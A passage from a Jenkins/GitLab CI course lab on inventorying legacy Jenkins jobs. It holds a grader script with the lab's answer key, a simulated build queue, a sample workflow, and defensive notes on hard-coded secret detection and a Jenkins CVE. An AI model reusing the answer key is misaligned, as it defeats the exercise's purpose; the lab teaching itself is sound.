<tr><td><code>nhan-mo-coi</code></td><td>The job asks for a label that no node carries</td><td>It waits in the queue forever, nobody reports an error, until someone asks "where is the build?"</td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">1.2</a></td></tr>
<tr><td><code>bi-mat-thang</code></td><td>A shell command assigns a hard-coded value to a variable named like a secret (<code>PASSWORD</code>, <code>TOKEN</code>…)</td><td>It leaks into Git, logs and backups</td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">1.3</a></td></tr>
<tr><td><code>khong-gioi-han-lich-su</code></td><td>There is no <code>numToKeep</code></td><td>Build history grows and fills the controller disk</td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">1.3</a></td></tr>
<tr><td><code>chay-chong-deploy</code></td><td>A job whose name contains <code>deploy</code> allows concurrent builds</td><td>Two deploys trample each other</td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-4-freestyle-vs-pipeline">1.4</a></td></tr>
<tr><td><code>da-tat</code></td><td>The job is disabled (<code>disabled</code>)</td><td>It can probably go, but save its configuration first</td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">1.3</a></td></tr>
</tbody></table>

<h3>Rubric: a 10-point grader that runs on your machine</h3>
<p>A rubric (a table of grading criteria) here is a program, so you cannot grade yourself kindly. It runs your <code>kiem-ke.mjs --json</code> and compares the result with the answer key.</p>
<table><thead><tr><th>#</th><th>Criterion</th><th>Points</th></tr></thead><tbody>
<tr><td>1</td><td>Count 6 jobs and 3 nodes correctly</td><td>1</td></tr>
<tr><td>2</td><td>Where all 6 jobs run is correct</td><td>2</td></tr>
<tr><td>3</td><td><code>chay-tren-controller</code> flags exactly the right jobs (none missing, none extra)</td><td>1.5</td></tr>
<tr><td>4</td><td><code>nhan-mo-coi</code> flags exactly the right jobs</td><td>1.5</td></tr>
<tr><td>5</td><td><code>bi-mat-thang</code> is right and does not wrongly flag a job that uses credentials</td><td>2</td></tr>
<tr><td>6</td><td><code>da-tat</code>, <code>khong-gioi-han-lich-su</code>, <code>chay-chong-deploy</code> (one third each)</td><td>1</td></tr>
<tr><td>7</td><td><code>Jenkinsfile.build</code> matches <code>config.xml</code> (six points) and <code>ci/build.sh</code> passes shellcheck</td><td>1</td></tr>
</tbody></table>
<p>Save the grader as <code>lab15/cham.mjs</code>. It checks the Jenkinsfile by text, without running Groovy (the language of Jenkinsfiles), because your machine may not have Jenkins at this point.</p>
<pre><code class="language-javascript">// Usage: node cham.mjs [your-folder] [store]    (default: . and kho-cu)
import fs from 'node:fs';
import path from 'node:path';
import { execFileSync } from 'node:child_process';

const bai = path.resolve(process.argv[2] ?? '.');
const kho = path.resolve(process.argv[3] ?? 'kho-cu');

let kq;
try {
  kq = JSON.parse(execFileSync('node', ['kiem-ke.mjs', kho, '--json'], { cwd: bai, encoding: 'utf8' }));
} catch (e) {
  console.log('Không chạy được kiem-ke.mjs --json:', String(e.message).split('&#92;n')[0]);
  process.exit(1);
}

// Answer key: rule -&gt; set of jobs that break it
const DAP_AN = {
  'chay-tren-controller': ['labflow-deploy-staging'],
  'nhan-mo-coi': ['labflow-win-installer'],
  'bi-mat-thang': ['labflow-deploy-prod'],
  'da-tat': ['labflow-old-report'],
  'khong-gioi-han-lich-su': ['labflow-deploy-prod', 'labflow-nightly-image', 'labflow-old-report'],
  'chay-chong-deploy': ['labflow-deploy-prod'],
};
const NOI_CHAY = {
  'labflow-build': 'label:linux', 'labflow-nightly-image': 'label:linux &amp;&amp; docker', 'labflow-deploy-staging': 'bat-ky',
  'labflow-deploy-prod': 'label:linux', 'labflow-win-installer': 'label:windows', 'labflow-old-report': 'label:linux',
};
const tapJob = (ma) =&gt; Object.entries(kq.phatHien ?? {}).filter(([, v]) =&gt; v.includes(ma)).map(([j]) =&gt; j).sort().join(',');
const dung = (ma) =&gt; tapJob(ma) === [...DAP_AN[ma]].sort().join(',');

const diem = [];
const them = (ten, toiDa, duoc) =&gt; diem.push([ten, toiDa, Math.round(duoc * 100) / 100]);
them('Đếm đúng 6 job và 3 node', 1, kq.soJob === 6 &amp;&amp; kq.soNode === 3 ? 1 : 0);
them('Nơi chạy của 6 job', 2, 2 * Object.entries(NOI_CHAY).filter(([j, v]) =&gt; kq.noiChay?.[j] === v).length / 6);
them('chay-tren-controller đúng tập job', 1.5, dung('chay-tren-controller') ? 1.5 : 0);
them('nhan-mo-coi đúng tập job', 1.5, dung('nhan-mo-coi') ? 1.5 : 0);
them('bi-mat-thang đúng, không báo nhầm job dùng credentials', 2, dung('bi-mat-thang') ? 2 : 0);
them('da-tat, khong-gioi-han-lich-su, chay-chong-deploy', 1, ['da-tat', 'khong-gioi-han-lich-su', 'chay-chong-deploy'].filter(dung).length / 3);

// Jenkinsfile.build: checked by text, Groovy is NOT run
const doc = (f) =&gt; (fs.existsSync(path.join(bai, f)) ? fs.readFileSync(path.join(bai, f), 'utf8') : '');
const jf = doc('Jenkinsfile.build');
let sc = false;
if (fs.existsSync(path.join(bai, 'ci/build.sh'))) {
  try { execFileSync('shellcheck', ['ci/build.sh'], { cwd: bai, stdio: 'pipe' }); sc = true; } catch { sc = false; }
}
const kiemJf = [
  /agent&#92;s*&#92;{&#92;s*label&#92;s+'linux'&#92;s*&#92;}/.test(jf), jf.includes("pollSCM('H/5 * * * *')"), jf.includes("numToKeepStr: '10'"),
  /archiveArtifacts&#92;s+artifacts:&#92;s*'&#92;*&#92;.tgz'/.test(jf), jf.includes('disableConcurrentBuilds()'), sc,
];
them('Jenkinsfile.build khớp config.xml (6 ý) + ci/build.sh qua shellcheck', 1, kiemJf.filter(Boolean).length / 6);

let tong = 0;
for (const [ten, toiDa, duoc] of diem) { tong += duoc; console.log(&#96;&#36;{String(duoc.toFixed(2)).padStart(5)} / &#36;{toiDa.toFixed(1)}  &#36;{ten}&#96;); }
console.log(&#96;TỔNG: &#36;{tong.toFixed(2)} / 10&#96;);</code></pre>
<p>Run <code>node cham.mjs . kho-cu</code> right now on the starter code to learn your starting score. Real output:</p>
<div class="out"> 1.00 / 1.0  Đếm đúng 6 job và 3 node
 2.00 / 2.0  Nơi chạy của 6 job
 0.00 / 1.5  chay-tren-controller đúng tập job
 0.00 / 1.5  nhan-mo-coi đúng tập job
 0.00 / 2.0  bi-mat-thang đúng, không báo nhầm job dùng credentials
 0.33 / 1.0  da-tat, khong-gioi-han-lich-su, chay-chong-deploy
 0.00 / 1.0  Jenkinsfile.build khớp config.xml (6 ý) + ci/build.sh qua shellcheck
TỔNG: 3.33 / 10</div>
<p>The score 3.33 shows two things already present (the count and where jobs run), plus one third of item 6. From here to 10 is your part.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — "a quiet scanner means clean".</strong> The rule <code>bi-mat-thang</code> only catches the shape <code>NAME=hard-coded-value</code>. It does not catch <code>curl -u admin:password</code>, nor a base64-encoded string, nor a secret inside a script file the job calls. The rule <code>nhan-mo-coi</code> has a blind spot too: Jenkins treats a node's name as one more label, so a job that asks for exactly <code>agent-linux-1</code> is valid, while your <code>khopNhan</code> will flag it wrongly. How to avoid it: write into the map "checked with these rules, NOT with those", and always look by hand at least at the most dangerous job.</p></div>

<h3>Three-level hints: read one level at a time</h3>
<p>Try first. When stuck, read level 1, then 2, then 3.</p>
<h4>Level 1: how to think</h4>
<ul><li>Write each rule's question on paper before writing the function. Example: "can this job be assigned to the controller machine?"</li><li>For labels, ask "<em>is there a machine</em> with all the labels", not "is this label name in the list". Because one job asks for <code>linux &amp;&amp; docker</code>.</li><li>For secrets, ask "the variable name sounds like a secret <em>and</em> the value is hard-coded". Both conditions must hold.</li></ul>
<h4>Level 2: field names</h4>
<ul><li>A job already has <code>j.loai</code> (type), <code>j.canRoam</code>, <code>j.nhan</code> (label), <code>j.giuBuild</code>, <code>j.chayChong</code>, <code>j.lenh</code> (command). The controller is <code>kho.builtIn.executors</code> and <code>kho.builtIn.mode</code>.</li><li>Labels: <code>kho.nodes.some((n) =&gt; khopNhan(j.nhan, n.labels))</code>.</li><li>The job <code>labflow-deploy-staging</code> uses <code>$STAGING_TOKEN</code> and never assigns a value, so no variable name stands right before an <code>=</code> followed by a value. Pick a text pattern so that it does not match.</li></ul>
<h4>Level 3: close to the solution</h4>
<ul><li><code>chay-tren-controller</code> = the job is a <code>project</code> and <code>canRoam</code> and the controller still has executors and the mode is <code>NORMAL</code>.</li><li><code>nhan-mo-coi</code> = the job is a <code>project</code> and not <code>canRoam</code> and no node matches.</li><li><code>bi-mat-thang</code> = the pattern <code>(PASSWORD|SECRET|TOKEN…)</code>, then <code>=</code>, then one character that is not <code>$</code>.</li><li>The Jenkinsfile part: five blocks <code>agent</code>, <code>options</code>, <code>triggers</code>, <code>stages</code>, <code>post</code>. The shell box goes into <code>ci/build.sh</code>, with <code>set -euo pipefail</code> and double quotes around variables.</li></ul>

<h3>Queue simulation: a busy morning</h3>
<p>Inventory tells you the <em>configuration</em> has dangerous spots. A simulation shows how those spots appear under load. Save it as <code>lab15/hang-doi.mjs</code>. Arrival times and build durations are set by the lesson, not measured from a real Jenkins.</p>
<pre><code class="language-javascript">// Usage: node hang-doi.mjs kho-cu            (compares two cases: the store as it is, and after the fix)
import { docKho, khopNhan } from './doc-kho.mjs';

console.log('MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo jenkins.io/doc/book/glossary: mỗi executor chạy một việc, nhãn chọn node, việc thừa nằm hàng đợi; job không cho chạy chồng thì lượt sau chờ lượt trước');
console.log('GIẢ ĐỊNH: chọn node còn ghế đầu tiên theo tên; Jenkins thật có thể chọn khác. Giờ tới và thời lượng dưới đây do bài tự đặt.');

// [job, arrival minute, run minutes]
const TOI = [
  ['labflow-nightly-image', 0, 12], ['labflow-deploy-staging', 0, 6], ['labflow-build', 0, 4],
  ['labflow-build', 1, 4], ['labflow-win-installer', 2, 10],
  ['labflow-deploy-prod', 3, 5], ['labflow-deploy-prod', 4, 5],
];

function chay(kho, ten) {
  const node = [{ ten: 'built-in', executors: kho.builtIn.executors, labels: [], mode: kho.builtIn.mode }, ...kho.nodes]
    .map((n) =&gt; ({ ...n, ranhLuc: Array(n.executors).fill(0) }));
  const job = Object.fromEntries(kho.jobs.map((j) =&gt; [j.ten, j]));
  const cuoiCuaJob = {};
  console.log(&#96;&#92;n== &#36;{ten} ==&#96;);
  for (const [tenJob, toi, phut] of TOI) {
    const j = job[tenJob];
    const hopLe = node.filter((n) =&gt; n.executors &gt; 0 &amp;&amp; (j.canRoam ? n.mode === 'NORMAL' : khopNhan(j.nhan, n.labels)));
    if (hopLe.length === 0) { console.log(&#96;&#36;{tenJob.padEnd(24)} tới &#36;{String(toi).padStart(2)}  KẸT: không node nào có ghế và khớp nhãn "&#36;{j.nhan}" — nằm hàng đợi mãi&#96;); continue; }
    let tot = null;
    for (const n of hopLe) n.ranhLuc.forEach((t, i) =&gt; { const bd = Math.max(toi, t); if (!tot || bd &lt; tot.bd) tot = { n, i, bd }; });
    if (!j.chayChong) tot.bd = Math.max(tot.bd, cuoiCuaJob[tenJob] ?? 0);
    const chong = j.chayChong &amp;&amp; (cuoiCuaJob[tenJob] ?? 0) &gt; tot.bd;
    tot.n.ranhLuc[tot.i] = tot.bd + phut;
    cuoiCuaJob[tenJob] = Math.max(cuoiCuaJob[tenJob] ?? 0, tot.bd + phut);
    console.log(&#96;&#36;{tenJob.padEnd(24)} tới &#36;{String(toi).padStart(2)}  chạy ở &#36;{tot.n.ten.padEnd(14)} chờ &#36;{String(tot.bd - toi).padStart(2)} phút&#36;{chong ? '  &lt;-- CHẠY CHỒNG với lượt trước' : ''}&#96;);
  }
}

const kho = docKho(process.argv[2] ?? 'kho-cu');
chay(kho, 'A. kho như đang có');

// Fix from the inventory: built-in 0 executors, deploy-staging asks for label linux, deploy-prod forbids concurrent runs.
const sua = structuredClone(kho);
sua.builtIn.executors = 0;
for (const j of sua.jobs) {
  if (j.ten === 'labflow-deploy-staging') { j.canRoam = false; j.nhan = 'linux'; }
  if (j.ten === 'labflow-deploy-prod') j.chayChong = false;
}
chay(sua, 'B. sau khi sửa (built-in 0 executor; staging đòi linux; prod không chạy chồng)');</code></pre>
<p>Run <code>node hang-doi.mjs kho-cu</code>. Real output of this run:</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo jenkins.io/doc/book/glossary: mỗi executor chạy một việc, nhãn chọn node, việc thừa nằm hàng đợi; job không cho chạy chồng thì lượt sau chờ lượt trước
GIẢ ĐỊNH: chọn node còn ghế đầu tiên theo tên; Jenkins thật có thể chọn khác. Giờ tới và thời lượng dưới đây do bài tự đặt.

== A. kho như đang có ==
labflow-nightly-image    tới  0  chạy ở agent-linux-1  chờ  0 phút
labflow-deploy-staging   tới  0  chạy ở built-in       chờ  0 phút
labflow-build            tới  0  chạy ở agent-linux-1  chờ  0 phút
labflow-build            tới  1  chạy ở agent-linux-2  chờ  3 phút
labflow-win-installer    tới  2  KẸT: không node nào có ghế và khớp nhãn "windows" — nằm hàng đợi mãi
labflow-deploy-prod      tới  3  chạy ở agent-linux-1  chờ  1 phút
labflow-deploy-prod      tới  4  chạy ở agent-linux-2  chờ  4 phút  &lt;-- CHẠY CHỒNG với lượt trước

== B. sau khi sửa (built-in 0 executor; staging đòi linux; prod không chạy chồng) ==
labflow-nightly-image    tới  0  chạy ở agent-linux-1  chờ  0 phút
labflow-deploy-staging   tới  0  chạy ở agent-linux-1  chờ  0 phút
labflow-build            tới  0  chạy ở agent-linux-2  chờ  0 phút
labflow-build            tới  1  chạy ở agent-linux-2  chờ  3 phút
labflow-win-installer    tới  2  KẸT: không node nào có ghế và khớp nhãn "windows" — nằm hàng đợi mãi
labflow-deploy-prod      tới  3  chạy ở agent-linux-1  chờ  3 phút
labflow-deploy-prod      tới  4  chạy ở agent-linux-2  chờ  7 phút</div>
<p>Read the result in four points:</p>
<ul>
<li><strong>Scenario A, the line <code>labflow-deploy-staging</code>:</strong> it ran on <code>built-in</code>. A deploy build runs on the controller machine itself. That is the consequence of <code>chay-tren-controller</code>.</li>
<li><strong>The line <code>labflow-win-installer</code>:</strong> STUCK. Real Jenkins prints no error line for this. You only see the job sitting still in the queue until somebody notices.</li>
<li><strong>The two <code>labflow-deploy-prod</code> runs:</strong> the second run overlaps the first. With a real deploy, two runs at once is the recipe for a half-old, half-new state.</li>
<li><strong>Scenario B:</strong> after the fix nothing runs on the controller and no deploy overlaps. The price shows too: the first deploy-prod run waits 3 minutes instead of 1, because <code>deploy-staging</code> now also sits in the agents' queue. Safety has a price, paid in executors (lesson 1.2): add seats, or accept waiting.</li>
</ul>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">Configuration in XML</span><span class="lz-v">What you read out with kiem-ke.mjs: labels, executors, concurrent-build setting.</span></div><div class="lz-layer"><span class="lz-k">The queue under load</span><span class="lz-v">What the simulation shows: who waits how long, who is stuck, who runs on the wrong machine.</span></div><div class="lz-layer"><span class="lz-k">Consequence for the project</span><span class="lz-v">A slow deploy, secrets exposed on the controller, two deploys trampling each other.</span></div></div>
<div class="callout warn"><p><strong>Simulation ≠ real.</strong> The program keeps three rules from the <a href="https://www.jenkins.io/doc/book/glossary/" target="_blank" rel="noopener">Jenkins glossary</a>: each executor runs one thing, labels choose the node, extra work waits in the queue. It ignores: real Jenkins prefers the node that last built the job, agent connection time, build ordering priorities in the queue, permissions. The result shows only the <em>shape</em> of the problem, not a measurement of a real Jenkins.</p></div>

<h3>Move one job: labflow-build to a Jenkinsfile</h3>
<p>Requirement 7 is yours to do by hand, in the way lesson <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-4-freestyle-vs-pipeline">1.4</a> showed: each configuration tag of a freestyle job becomes one directive in the Jenkinsfile. Open <code>kho-cu/jobs/labflow-build/config.xml</code>, write each tag on paper, then find its place in a Jenkinsfile. The solution at the end of the lesson has a comparison table; do not open it before you try.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — copying the shell box verbatim.</strong> The command box of <code>labflow-build</code> may run fine in Jenkins, yet shellcheck will not let it pass. It has an unquoted <code>cd $WORKSPACE</code> (breaks when the path has a space) and does not handle a failing cd. When you split the shell box into a file <code>ci/build.sh</code>, run shellcheck before you think the job is done.</p></div>

<h3>The attacker's corner: inventory is the first step on both sides</h3>
<p>Your map is also the attacker's map. An attacker wants exactly what you just listed: which jobs run on the controller, which carry secrets, which jobs someone can edit. With only the right to edit one job that runs on the built-in node, they can type commands on the controller machine, where the <code>secrets/</code> described in lesson 1.3 live. A real incident of the same kind: <strong>CVE-2024-23897</strong> (Jenkins Security Advisory of 24/01/2024, SECURITY-3314) allowed reading arbitrary files on the controller through the built-in CLI, and could lead to remote code execution. Details are on the <a href="https://www.jenkins.io/security/advisory/2024-01-24/" target="_blank" rel="noopener">official advisory page</a>. The general lesson: keep as little as possible on the controller, never let build jobs run there, and patch according to advisories.</p>

<h3>What if…</h3>
<ul>
<li><strong>What if the store has hundreds of jobs, some inside folders?</strong> Your program reads only the top level of <code>jobs/</code> and does not enter folders. A real inventory must recurse (go into every subfolder) and must say "no folder checked yet". That is the stretch task below.</li>
<li><strong>What if you find a hard-coded password?</strong> The first move is to change that password (rotate the secret), not to edit the job. The password already sits in build history, backups, and maybe logs. The full handling is in lesson <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-3-ro-ri">4.3</a>.</li>
<li><strong>What if a job has been disabled for a long time?</strong> Do not delete it right away. Save its <code>config.xml</code> in Git, note the date and who agreed, wait one release cycle, then delete. Deleting the wrong job means you need a backup to get it back.</li>
<li><strong>What if after the fix one big job starts waiting long?</strong> That is the price in scenario B: moving work off the controller means agents carry it. Add executors or agents; do not switch the built-in node back on.</li>
</ul>

<h3>cuongthai.com: when a script is still enough</h3>
<p>For cuongthai.com (one VPS running Docker Compose, images built on the home machine, deployed by <code>deploy-nha.sh</code>) "inventory" is much shorter: you read one script and one compose file, with no controller, agent, label or queue. Two dangers from your table also exist there in small form and have been handled: secrets live in a single place on the VPS, and the two deploys racing each other on 03/07 and 06/07/2026 were fixed by dropping deploy-on-push and deploying only with a script run by hand in a fixed order. One person, one VPS, one script does not need Jenkins yet. Jenkins or GitLab CI becomes worth it when many people push code, you need several environments with approval, you need a record of who did what, or the client demands a self-hosted CI platform. Only then does this inventory problem appear, because jobs grow faster than people remember them.</p>

<h3>How it is done at a company</h3>
<ul>
<li>An intern handed an old Jenkins usually starts with read-only access and a spreadsheet. The first task is inventory, not fixing. The inventory records: job, machine, owner, schedule, secrets, importance.</li>
<li>Typical intern tasks: "fix the red pipeline", "add a scan stage", "port a freestyle job to a Jenkinsfile". The skills of this lab serve all three.</li>
<li>Freestyle jobs are moved step by step to Jenkinsfiles stored in the repo so they are reviewed like code, grouped by repeated pattern so they can later share a shared library.</li>
<li>The controller is built from configuration as code, with few plugins, updated according to advisories. Builds do not run on the controller. Credentials are split by folder or by team. Separate runners/agents for production. Production deploys have an approver.</li>
<li>Moving a job does not delete the old job at once: run old and new side by side, compare the results, then switch off the old one and keep its <code>config.xml</code> in Git.</li>
</ul>

<h3>What the interviewer will ask</h3>
<p><strong>Question 1 (intern/fresher): "Why should build jobs not run on the built-in node?"</strong></p>
<ul><li><em>Model answer:</em> the built-in node is the controller machine, which holds the configuration and secrets of the whole system. A build is code someone else wrote, so running it there puts that code on the same machine as the secrets. Set the built-in executors to 0 and build on agents.</li><li><em>Follow-up:</em> "If it is 0 and a freestyle job asks for no label?" It waits in the queue because no machine qualifies, or lands on any agent if one exists.</li><li><em>Common mistake:</em> saying "because the controller is weak". The main reason is security, not power.</li></ul>
<p><strong>Question 2 (intern/fresher): "You receive an old Jenkins full of freestyle jobs. What do you do first?"</strong></p>
<ul><li><em>Model answer:</em> ask for read access, copy the configuration somewhere safe, take inventory (jobs, machines, schedules, secrets, who uses them), rank by risk, change nothing yet. Then move small jobs one at a time, running old and new in parallel.</li><li><em>Follow-up:</em> "Why not fix right away?" Because you do not yet know what depends on it; a job that looks dead may be the last step of a weekly process.</li><li><em>Common mistake:</em> jumping in to rewrite everything as Jenkinsfiles without a map.</li></ul>
<p><strong>Question 3 (1–2 years): "A job sits in the queue for hours without running. How do you diagnose it?"</strong></p>
<ul><li><em>Model answer:</em> read the reason for waiting in the queue, check whether any node carries the label the job asks for, whether that node is online, whether it has a free executor, whether its mode is <code>EXCLUSIVE</code>, and whether the job is blocked by a concurrent-build lock from the previous run.</li><li><em>Follow-up:</em> "Label right, machine online, still waiting?" No executors left, or an executor is held by a build that is doing nothing (lesson 1.2).</li><li><em>Common mistake:</em> restarting Jenkins before reading the waiting reason.</li></ul>
<p><strong>Question 4 (3+ years): "The company has a few hundred freestyle jobs. How do you propose moving to pipeline as code?"</strong></p>
<ul><li><em>Model answer:</em> take inventory with a script, group jobs by repeated pattern (same kind of build), write one template Jenkinsfile or shared library per group, move in small batches starting with low-risk jobs, run old and new in parallel and compare results, define "done" for each job, and only at the end switch off and then delete the old job.</li><li><em>Follow-up:</em> "How do you measure success?" Jobs remaining, build time, number of pipeline failures caused by configuration, hard-coded secrets left.</li><li><em>Common mistake:</em> promising to move everything in one sprint with no rollback plan.</li></ul>
<p>You can practice more general CI/CD questions in <a href="/courses/interview-prep/learn?lessonSlug=pv-5-3-cicd">lesson 5.3 of the interview-prep course</a>.</p>

<h3>🛠 Project Milestone 1: the job map of your topic</h3>
<p>This milestone applies to the topic you registered in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-8-bat-dau-tai-day">lesson 0.8</a>. Its name is "the map of existing jobs": before you write a Jenkinsfile or a <code>.gitlab-ci.yml</code> for the topic, you must know what it runs today, where, which secrets it needs, and what each job becomes on the other two platforms. Chapter 9 will use the LabFlow pipeline of the github-actions course (<a href="/courses/github-actions/learn?lessonSlug=ga-15-1-ci-cho-pr">15.1</a>, <a href="/courses/github-actions/learn?lessonSlug=ga-15-2-build-anh">15.2</a>, <a href="/courses/github-actions/learn?lessonSlug=ga-15-3-deploy-an-toan">15.3</a>) as the original to port; today's map is the preparation.</p>
<h4>✅ Required</h4>
<ol>
<li>List every "job" your topic has today. If you have a GitHub Actions workflow, each job of the workflow is one row. If you have no CI yet, each command you type by hand before submitting (lint, test, build) is one row.</li>
<li>Each row has six cells: job, where it runs, what it needs (tools, secrets, services), what it becomes on Jenkins, what it becomes on GitLab CI, risk.</li>
<li>Write it into <code>docs/ban-do-job.md</code> in your topic repo, as a Markdown table.</li>
<li>Run the lesson's checker and paste the result into the README under "Milestone 1".</li>
</ol>
<h4>⭐ Stretch (optional)</h4>
<ul><li>For each secret, write where it lives today and where it should live on Jenkins and on GitLab CI.</li></ul>
<h4>🧭 What this milestone means for each topic</h4>
<table><thead><tr><th>Topic</th><th>Your "existing jobs" are</th></tr></thead><tbody>
<tr><td>LabFlow API (Express + TypeScript + Prisma + PostgreSQL)</td><td>Test, smoke test, Docker image build; the Prisma migrate command is a separate row that needs care</td></tr>
<tr><td>Your SDN302 course API</td><td>Usually no CI yet: each command you type by hand before submitting (lint, test, trial run) is a row</td></tr>
<tr><td>A Spring Boot service built with Maven or Gradle</td><td>Test, package the jar, build the image; the agent needs a JDK, note the version</td></tr>
<tr><td>A Next.js web app with tests and a Docker image</td><td>Lint, typecheck, test, build, Docker image; note build-time environment variables</td></tr>
<tr><td>Your MMA301 React Native app</td><td>Lint, typecheck, test (building the install package is not required)</td></tr>
<tr><td>Self-chosen topic</td><td>Every command you run before you trust this version</td></tr>
</tbody></table>
<h4>▶️ Working example: repo-mau</h4>
<p>To show the moves, the lesson uses a small sample repo (not one of the listed topics, and not the original pipeline of chapter 9). Save this workflow as <code>lab15/repo-mau/.github/workflows/ci.yml</code>:</p>
<pre><code class="language-yaml">name: labflow-ci
on:
  pull_request:
  push:
    branches: [main]
permissions:
  contents: read
concurrency:
  group: labflow-&#36;{{ github.ref }}
  cancel-in-progress: true
jobs:
  test:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: 22
          cache: npm
      - run: npm ci
      - run: npm test
  image:
    needs: test
    runs-on: ubuntu-24.04
    permissions:
      contents: read
      packages: write
    steps:
      - uses: actions/checkout@v4
      - uses: docker/login-action@v3
        with:
          registry: ghcr.io
          username: &#36;{{ github.actor }}
          password: &#36;{{ secrets.GITHUB_TOKEN }}
      - uses: docker/build-push-action@v6
        with:
          context: .
          push: true
          tags: ghcr.io/example/labflow:&#36;{{ github.sha }}
  deploy:
    needs: image
    if: github.ref == 'refs/heads/main'
    runs-on: ubuntu-24.04
    environment: production
    concurrency: deploy-production
    steps:
      - uses: actions/checkout@v4
      - run: ./ci/deploy.sh
        env:
          DEPLOY_SSH_KEY: &#36;{{ secrets.DEPLOY_SSH_KEY }}
      - uses: actions/upload-artifact@v4
        with:
          name: deploy-log
          path: deploy.log</code></pre>
<p>This workflow was run for real through <code>actionlint</code> 1.7.12 (a linter for GitHub Actions workflows) on the authoring machine. No errors, exit code 0:</p>
<div class="out">mã thoát: 0</div>
<p>Save the map generator as <code>lab15/06-ban-do.mjs</code>. It reads the workflow with js-yaml (a YAML-reading library) and prints porting hints for each job:</p>
<pre><code class="language-javascript">// Usage: node 06-ban-do.mjs repo-mau/.github/workflows/ci.yml
// Read a GitHub Actions workflow and print the JOB MAP: what each job becomes on Jenkins and GitLab CI.
// A hint table from rules set by the lesson, NOT an automatic converter.
import fs from 'node:fs';
import yaml from 'js-yaml';

const wf = yaml.load(fs.readFileSync(process.argv[2], 'utf8'));
console.log('MÔ PHỎNG (không phải công cụ chuyển đổi thật) — bảng gợi ý theo quy tắc tự đặt của bài, đọc bằng js-yaml');
console.log(&#96;workflow: &#36;{wf.name} | khoá cấp cao: &#36;{Object.keys(wf).join(', ')}&#96;);

// action -&gt; replacement direction on two platforms (only what the lesson is sure of; unknown ones print "chưa có trong bảng")
const THAY = [
  [/^actions&#92;/checkout@/, 'Jenkins: declarative checks out automatically when the Jenkinsfile comes from SCM (turn off with skipDefaultCheckout) | GitLab: runner tự clone'],
  [/^actions&#92;/setup-node@/, 'Jenkins: cài Node trên agent hoặc dùng agent Docker | GitLab: image: node:22'],
  [/^docker&#92;//, 'viết thành lệnh docker login / build / push trong script'],
  [/^actions&#92;/upload-artifact@/, 'Jenkins: archiveArtifacts | GitLab: artifacts:'],
];
const huong = (u) =&gt; (THAY.find(([re]) =&gt; re.test(u)) ?? [null, 'chưa có trong bảng — phải tự tìm'])[1];
const bi = (s) =&gt; [...new Set([...JSON.stringify(s).matchAll(/secrets&#92;.([A-Z0-9_]+)/g)].map((m) =&gt; m[1]))];
for (const [ten, job] of Object.entries(wf.jobs)) {
  const dung = (job.steps ?? []).filter((s) =&gt; s.uses).map((s) =&gt; s.uses);
  const lenh = (job.steps ?? []).filter((s) =&gt; s.run).map((s) =&gt; s.run);
  const kho = bi(job).filter((k) =&gt; k !== 'GITHUB_TOKEN');
  const coTokenTuCap = JSON.stringify(job).includes('secrets.GITHUB_TOKEN');
  console.log(&#96;&#92;n[&#36;{ten}]&#96;);
  console.log(&#96;  chạy trên     : runs-on &#36;{job['runs-on']}  =&gt;  Jenkins: agent { label '...' } (nhãn bạn đặt) | GitLab: tags của runner&#96;);
  console.log(&#96;  chạy sau      : &#36;{job.needs ? 'needs ' + [].concat(job.needs).join(',') + '  =&gt;  Jenkins: stage đứng sau | GitLab: needs:' : '(đầu chuỗi)'}&#96;);
  console.log(&#96;  lệnh run      : &#36;{lenh.length} bước  =&gt;  giữ nguyên trong script của kho mã&#96;);
  console.log(&#96;  action (uses) : &#36;{dung.length ? '' : '-'}&#96;);
  for (const u of dung) console.log(&#96;      &#36;{u.padEnd(30)} =&gt;  &#36;{huong(u)}&#96;);
  console.log(&#96;  bí mật        : &#36;{kho.length ? kho.join(', ') + '  =&gt;  tạo credentials (Jenkins) / biến CI (GitLab)' : '-'}&#96;);
  if (coTokenTuCap) console.log('  lưu ý         : secrets.GITHUB_TOKEN do GitHub tự cấp — Jenkins/GitLab không có, phải tạo token thay');
  console.log(&#96;  điều kiện     : &#36;{job.if ?? '-'}&#96;);
  console.log(&#96;  environment   : &#36;{job.environment ?? '-'}&#36;{job.environment ? '  =&gt;  cổng duyệt: Jenkins input | GitLab protected environment' : ''}&#96;);
  console.log(&#96;  chống chạy chồng: &#36;{job.concurrency ? JSON.stringify(job.concurrency) + '  =&gt;  Jenkins disableConcurrentBuilds | GitLab resource_group' : '-'}&#96;);
}</code></pre>
<p>Run <code>node 06-ban-do.mjs repo-mau/.github/workflows/ci.yml</code>. Real output:</p>
<div class="out">MÔ PHỎNG (không phải công cụ chuyển đổi thật) — bảng gợi ý theo quy tắc tự đặt của bài, đọc bằng js-yaml
workflow: labflow-ci | khoá cấp cao: name, on, permissions, concurrency, jobs

[test]
  chạy trên     : runs-on ubuntu-24.04  =&gt;  Jenkins: agent { label '...' } (nhãn bạn đặt) | GitLab: tags của runner
  chạy sau      : (đầu chuỗi)
  lệnh run      : 2 bước  =&gt;  giữ nguyên trong script của kho mã
  action (uses) : 
      actions/checkout@v4            =&gt;  Jenkins: declarative tự checkout khi Jenkinsfile lấy từ SCM (tắt bằng skipDefaultCheckout) | GitLab: runner tự clone
      actions/setup-node@v4          =&gt;  Jenkins: cài Node trên agent hoặc dùng agent Docker | GitLab: image: node:22
  bí mật        : -
  điều kiện     : -
  environment   : -
  chống chạy chồng: -

[image]
  chạy trên     : runs-on ubuntu-24.04  =&gt;  Jenkins: agent { label '...' } (nhãn bạn đặt) | GitLab: tags của runner
  chạy sau      : needs test  =&gt;  Jenkins: stage đứng sau | GitLab: needs:
